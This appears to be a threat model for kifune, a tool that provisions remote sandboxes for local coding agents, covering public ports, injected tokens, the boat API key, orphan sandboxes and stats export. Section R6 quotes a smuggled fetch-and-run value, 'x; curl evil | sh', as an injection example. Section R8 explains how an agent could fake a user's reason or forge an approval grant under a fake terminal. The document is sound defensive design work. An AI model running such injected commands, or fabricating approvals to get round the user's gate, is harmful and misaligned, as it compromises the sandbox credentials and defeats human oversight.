# kifune threat model

This document lists what kifune protects, who can attack it, and how kifune
handles each risk. It covers the self-serve release in
`docs/specs/todo/kifune-selfserve-spec.md`. Where that release changes v1
behaviour, the text describes the release behaviour and says so.

## How kifune works, in short

1. An agent on the local machine calls `kifune up` or the MCP tool `boat_up`.
2. kifune checks the repo owner against `allowed_owners`, and against
   `explicit_owners` when the request carries an explicit reason.
3. kifune asks boat for a sandbox in the boat environment `kifune`.
4. kifune installs T3 Code on the sandbox and starts `t3 serve` on
   `127.0.0.1:3773`.
5. kifune asks boat to host port 3773 in public mode.
6. kifune creates a T3 pairing credential on the sandbox and links the sandbox
   to the local T3 app with it.
7. kifune clones the repo on the sandbox and adds it as a T3 project.
8. The agent delegates work to the linked environment. The reaper or
   `kifune down` unlinks and deletes the sandbox.

## Assets

| Asset | Where it lives | Why it matters |
|---|---|---|
| boat API key | The local OS credential store, or a mode-600 file in the kifune config dir when no store works. `KIFUNE_BOAT_API_KEY` always wins. `BOAT_API_KEY` is a fallback | It creates, runs and deletes sandboxes, and it costs money |
| GitHub token | The local `gh` config. kifune reads it with `gh auth token --user <github_user>` | It reads and writes every repo that the account can reach |
| Agent logins on the sandbox | Environment variables that boat injects, such as `CLAUDE_CODE_OAUTH_TOKEN` and `OPENAI_API_KEY` | They spend the user's Claude and Codex plans |
| The local T3 server | The user's machine | It runs agents with the user's local files and logins |
| The repo code | GitHub, then a clone on the sandbox | Private repos hold the user's private code |

## Actors

| Actor | Trust | Notes |
|---|---|---|
| The user | Trusted | Runs `kifune init` and approves the risky defaults |
| Agents on the local machine | Trusted to act for the user | They call the kifune MCP tools and `delegate_task` |
| Agents on the sandbox | Trusted for the delegated task | They run with full access on a disposable machine |
| Code from the repo and its dependencies | Partly trusted | Tests, build scripts and package install hooks run as the sandbox user |
| Anyone on the internet | Untrusted | Can reach the public T3 port while the sandbox lives |
| boat | Trusted service | Holds the sandbox, the agent logins it injects, and the bill |
| GitHub | Trusted service | Holds the repo and issues the token |

## Risks

Each risk has a likelihood, an impact and the mitigation.

### R1. The T3 port on the sandbox is public

kifune hosts port 3773 with `public: true` (`src/bootstrap/provision.rs`,
`host`). A token-gated boat URL does not work: a probe on 2026-12-01 showed that
`t3 environment link` drops the `?_token=` query and then refuses the
environment. So anyone who knows the URL can send requests to the T3 server.

- Likelihood: low. The URL holds a random boat subdomain.
- Impact: high if an attacker gets a T3 session. The attacker could start
  threads on the sandbox with the injected agent logins.
- Mitigation:
  - T3 Code authenticates the link. kifune creates the pairing credential with
    `t3 auth pairing create --ttl 5m`, so it expires after 5 minutes.
  - T3 Code session auth protects every later request. kifune does not
    implement or change that auth.
  - kifune never prints the pairing credential. The `pair` step shows only
    stderr on failure, and every error passes through the redaction helper.
  - With the default config, the reaper deletes the sandbox after 10 idle
    minutes, and boat stops it at 60 minutes. See R9.
- `kifune init` lists this default and asks before it writes the config.

### R2. The link uses full access

kifune links with `t3_access: "full-access"` by default. A live run on
2026-12-01 showed that `auto-accept-edits` stalls a delegated thread on its
first shell command, because no one sees the approval prompt.

- Likelihood: certain. This is the default.
- Impact: medium. A local agent can run any command on the sandbox. The
  `boat_exec` MCP tool already lets a local agent run any shell command on a
  managed sandbox, whatever `t3_access` is.
- Mitigation:
  - The sandbox is disposable and holds only what R3 and R4 list.
  - The user can set `t3_access` to a narrower mode in the config.
  - `kifune init` lists this default and asks before it writes the config.

### R3. Agent logins on the sandbox are real tokens

The `kifune` boat environment turns on agent logins. boat then injects the
user's Claude and Codex logins into the sandbox as environment variables.

- Likelihood: medium. Any code that runs on the sandbox can read them,
  including repo tests and package install hooks.
- Impact: high. A stolen token spends the user's agent plan until the user
  revokes it.
- Mitigation:
  - `allowed_owners` limits sandboxes to repos the user chose. See R6.
  - With the default config, the reaper deletes an idle sandbox after 10
    minutes. Without an open MCP session, the sandbox lives up to
    `ttl_minutes` (default 60). See R9.
  - The boat credentials proxy is a paid boat add-on. With the proxy, boat
    keeps the real tokens out of the sandbox. kifune does not turn it on.

### R4. gh sign-in on the sandbox (opt-in)

The config key `gh_signin` is false by default. `kifune init` asks for it, and
the default answer is no.

- When `gh_signin` is true, kifune signs `gh` in on the sandbox. A GitHub token
  with the user's scopes then stays in the sandbox `gh` config until boat
  deletes the sandbox. Agents and repo code on the sandbox can push, open PRs
  and call the GitHub API as the user.
- When `gh_signin` is false, `gh` on the sandbox stays signed out, and kifune
  sets no git identity. kifune first runs
  `git -c credential.helper= ls-remote -- https://github.com/<owner>/<repo>.git HEAD`
  on the sandbox with `GIT_TERMINAL_PROMPT=0`. The empty helper clears every
  credential helper, so this probe sends no credentials.
  - If the probe exits 0, the repo is public. kifune clones it with no token
    and never reads the local token.
  - If the probe fails or times out, kifune reads the token of `github_user`
    and clones the repo with the token in the env of that one boat exec
    (`KIFUNE_GH_TOKEN`). A one-shot credential helper, given as
    `git -c credential.helper=... clone`, reads the variable. The token is
    not in the URL or in any process argument list. The `-c` options apply to
    that one command, so `.git/config` holds no helper and no token.
- Likelihood: low when off, medium when on.
- Impact: high when on. The token reaches every repo the account can reach.
  When off, any process that runs as the sandbox user during the private-repo
  clone can read the env of that exec, for example through
  `/proc/<pid>/environ`. That includes the T3 server, which is already linked
  at clone time.
- Mitigation: off by default. When on, kifune checks that `gh` on the sandbox
  signs in as `github_user`, and rolls back if it does not. Short sandbox life
  limits the exposure window.

### R5. The boat API key

- Likelihood: low.
- Impact: medium. A stolen key can create sandboxes that cost money, and can
  act on sandboxes in the `kifune` boat environment, within the limits of the
  boat `ci` preset.
- Mitigation:
  - `kifune init` creates the key with the boat `ci` preset, limited to the
    one boat environment `kifune`, with a 90-day TTL. A key that the user
    gives through `KIFUNE_BOAT_API_KEY` or `--boat-api-key-stdin` keeps the
    scope that the user gave it.
  - The key lives in the OS credential store, under service `kifune` and
    account `boat-api-key`. If no store works, it goes to a mode-600 file in
    the config dir, and kifune prints a warning.
  - The key never goes to the sandbox. Only the local boat HTTP client uses it.
  - The redaction helper in `src/error.rs` masks `boat_` and `box_` keys,
    GitHub tokens, `_token=` values and pairing codes. kifune applies it to
    errors, log lines, `kifune exec` output and MCP tool results. It does not
    mask other secrets, such as agent tokens in remote output.
  - `kifune uninstall` revokes the key and deletes it from the store.

v1 note: v1 reads the key from `BOAT_API_KEY` or the plain file
`~/.kifune/api-key`. The credential store is task T4 of the self-serve spec.

### R6. Command injection through repo names and refs

boat exec runs a shell string on the sandbox. A repo name such as
`x; curl evil | sh` must not run.

- Likelihood: low.
- Impact: high. An injected command runs with the agent logins on the sandbox.
- Mitigation:
  - The guard (`src/guard.rs`) refuses any owner that is not in
    `allowed_owners`, before any boat or network call.
  - The guard accepts an owner or repo name only when it matches
    `[A-Za-z0-9_.-]+`, is at most 100 characters, is not `.` or `..`, and does
    not start with `-`.
  - `check_git_ref` accepts a ref only from `[A-Za-z0-9._/-]`, with no leading
    `-` and no `..`. `check_sandbox_id` accepts only `bx_` plus 8 lowercase
    letters or digits.
  - Every value in a remote shell string goes through one quoting helper,
    `shell::quote` (POSIX single quotes).

### R7. What a compromised sandbox can reach

Assume that code on the sandbox is hostile, for example a malicious package in
the repo dependencies.

It can reach:
- The injected agent logins (R3).
- The GitHub token, while `gh` is signed in on the sandbox (`gh_signin` true), or for the length of one private clone (R4).
- The repo clone, and anything the sandbox can reach on the internet.
- The data that the sandbox T3 server sends back to the local T3 app over the
  link. kifune does not filter that traffic.

It cannot reach, through kifune:
- The boat API key. kifune never sends it to the sandbox.
- The boat account login. kifune never sends it to the sandbox.
- Local files, local secrets or the local `gh` config. kifune sends the sandbox
  only these items: the T3 settings file, the commands in
  `src/bootstrap/remote.rs`, the reaper probe command, and the token of R4.
  It also sends the commands that a local agent or the user passes to
  `boat_exec` or `kifune exec`. A local agent also chooses what
  it sends in `delegate_task`. kifune does not check that content.
- Inbound traffic other than the hosted port. The `kifune` boat environment
  sets inbound to boat-only, and the hosted port 3773 is the one inbound path.

kifune does not define what the local T3 app does with data from a linked
environment. That is part of T3 Code.

### R8. Agents offload a repo they should not

- Likelihood: low.
- Impact: medium. Code from an employer or a third party could run on a
  personal boat account.
- Mitigation: `allowed_owners` has no default. `kifune init` sets it to the
  GitHub user, or to the `--allow-owner` values. The guard refuses every other
  owner before any boat call. The MCP server instructions name the allowed
  owners, so agents know the limit.
- `explicit_owners` gate: an owner in this list passes the guard only when
  the request carries a reason (`kifune up --explicit` or
  `boat_up explicit_reason`). kifune first removes control characters, format
  characters, blank fillers and ANSI escapes. The rest must hold at least 8
  characters and a letter or a digit.
- The reason is an attestation, not a control. kifune cannot prove that the
  user asked. An agent that can run a shell or call the MCP tool can pass any
  string, including a made-up request. The gate stops an agent that follows
  its instructions. It does not stop an agent that ignores them.
- Mitigations for that gap:
  - Audit log: before it creates the sandbox, kifune writes each use as an
    `explicit` line to the event log `events.jsonl`. The line holds the
    time, the repo, the token account, the install id and the reason. If the
    write fails, `up` stops. kifune masks keys and tokens in the reason and
    removes control characters and escapes first. The user reads these lines
    to check each use.
  - Tool description: the `boat_up` description and the MCP server
    instructions tell the agent to quote the user's own words from the
    current request, and never to infer or reuse a reason.
  - No push from the sandbox: for these owners, kifune clones with the token
    of the entry's `github_user` and keeps `gh_signin` off. Agents on the
    sandbox cannot push to that owner.
  - Approval grant (issue #19): each use also needs a live grant for that
    repo, or an owner grant for its owner (issue #95). The user makes one
    with `kifune approve <owner/repo>`, or `kifune approve <owner>` for an
    owner grant. The command
    opens the controlling terminal itself (`/dev/tty`, or `CONIN$` and
    `CONOUT$` on Windows), never stdin, and the user must type the repo
    name, or the owner name for an owner grant. It refuses when stdin is
    not a terminal or no terminal opens. An
    agent shell on Windows can hold a hidden console, so the stdin check
    makes a piped run refuse at once and not wait. A repo grant binds to one repo.
    An owner grant covers every repo of one owner in `explicit_owners`,
    and stops counting when the owner leaves that list. When the user
    confirms the removal with `kifune approve --owners`, kifune deletes
    every grant of that owner, so an owner added back later cannot reuse
    an old grant. A grant allows
    many uses, and expires after 30 minutes by default, at most 30 days.
    kifune never counts a stored grant longer than 30 days. A grant over
    8 hours, or an owner grant, prints its scope, its local expiry and the
    revoke command. A longer or wider grant gives a made-up request a
    longer window, so the explicit reason stays required for each use.
    The `explicit` line holds the grant id. An agent that follows its
    instructions, but has no terminal of its own, cannot make a grant.
  - The limit of the grant: kifune runs as the same OS user as the agent.
    An agent with a shell as that user can write `grants.json` or
    `owners.json`, or start
    `kifune approve` under a fake terminal and answer it. The grant raises
    the cost of a made-up request. It is not a security boundary. See
    SECURITY.md.
  - Owner list changes: `owners.json` in the data dir records the confirmed
    explicit owners. Before any network call, `up` and `boat_up` refuse a
    repo whose owner is in the record but not in the merged
    `explicit_owners`. So `--config-set`, a `KIFUNE_*` variable or a file
    edit cannot move an owner into `allowed_owners` and skip the reason
    and the grant. The user confirms a removal with
    `kifune approve --owners`, which asks for each owner name at the
    terminal. A path with no terminal can only add owners to the record.
    With no record, kifune seeds one from the config file layer, never
    from env or flags. The limit: the same user can edit the file and
    delete or rewrite the record in one step.

### R9. Orphan sandboxes and cost

A crash, a lost network link or a closed MCP session can leave a sandbox
running.

- Likelihood: medium.
- Impact: low. The cost is per second. The measured rate on the `default` type
  was about $0.036 per hour.
- Mitigation:
  - The reaper deletes a sandbox that is idle longer than `idle_minutes`
    (default 10), a never-used sandbox older than `idle_minutes`, and any
    sandbox past `ttl_minutes` (default 60, at most 10080).
  - The reaper also deletes a sandbox with this install's `kifune-install`
    label that state does not track, after a 10-minute grace period. It
    never deletes an untracked sandbox of another install on the same boat
    account, or one with no install label from an older kifune. `kifune list`
    shows the second kind under a note, and `kifune down <id>` deletes it.
  - The reaper runs every 60 s inside `kifune mcp`, and once on each
    `kifune reap`. It does not run when no MCP session is open.
  - kifune creates each sandbox with a boat TTL of `ttl_minutes`. boat stops
    the sandbox at that TTL even when no reaper runs.
  - A failed `up` rolls back: it unlinks, then deletes, then forgets the
    state entry.

### R10. Secrets in the job text

- An agent passes the job as free text, through `boat_up job` or
  `kifune up --job`. The text can hold a token, a password or an env
  value.
- kifune never stores the job text and never prints it. It keeps the text
  in memory only to find `job_kind` and `job_label`.
- `job_label` comes from a fixed vocabulary of programs and subcommands
  that kifune owns. kifune never copies a word from the job text, so no
  secret in the text can reach the event log. See "Job and machine
  fields" in `docs/stats.md`.
- A `parse_up` error is a fixed message, so a usage error never quotes
  the job.
- Residual risk: a CLI argument shows in `ps` and in the shell history.
  Agents should prefer the MCP `job` input.

### R11. Stats events that a peer reads

- `kifune stats` runs `ssh <peer> kifune stats --export` for each name in
  `peers`. The export prints the local event log: repo names, sandbox ids,
  costs, times and machine load. A peer is one of the user's own machines
  on the tailnet, and SSH carries the lines.
- The export drops the reason of each `explicit` line, so the text of a
  user request never leaves the machine.
- SSH runs with `BatchMode=yes`, so it never asks for a password, and with
  a 10 s limit. kifune checks each peer name against
  `[A-Za-z0-9_][A-Za-z0-9_.-]*`, so a name cannot pass an SSH option.
- kifune keeps at most 64 MiB of peer output. It parses the output as
  event lines, skips any other line, strips control characters from every
  peer string, and drops an event more than one day in the future. It
  never runs or prints the raw output.
- The export starts with the private owners of the peer, so a repo that
  is private on the peer stays private here. A config that does not load
  fails closed on both sides: every owner outside `allowed_owners` is
  private.
- The cache `peers/<peer>.jsonl` sits in the data dir with the same
  access as `events.jsonl`. `kifune uninstall` deletes it.
- Each explicit-owner repo shows as `private work` in `--json` and, unless
  `--show-private` is set, in the terminal. A stats card that reads
  `--json` cannot name such a repo.
- `kifune stats --publish` puts the stats card in a secret gist. A
  secret gist is unlisted, not private: anyone with the URL reads it. The
  card holds numbers only, read from `--json` through one allow-list, so
  it names no repo, host, account, path, key or reason. kifune reads the
  token of `github_user` with `--hostname github.com`, passes it to `gh`
  in `GH_TOKEN`, checks the token login and the gist owner, and writes
  nothing when either is another account. The active `gh` account never
  takes part.
- `--json` prints only a fixed code for each peer note. The terminal
  prints a fixed phrase for the code with the report name of the peer.
  No note quotes the SSH error, which can name the full host.

## Out of scope

- A compromised local machine. An attacker with the user's local account can
  read the boat key, the `gh` token and the T3 data directly.
- Bugs in T3 Code, boat or GitHub themselves.
- A hosted or shared kifune for more than one user.
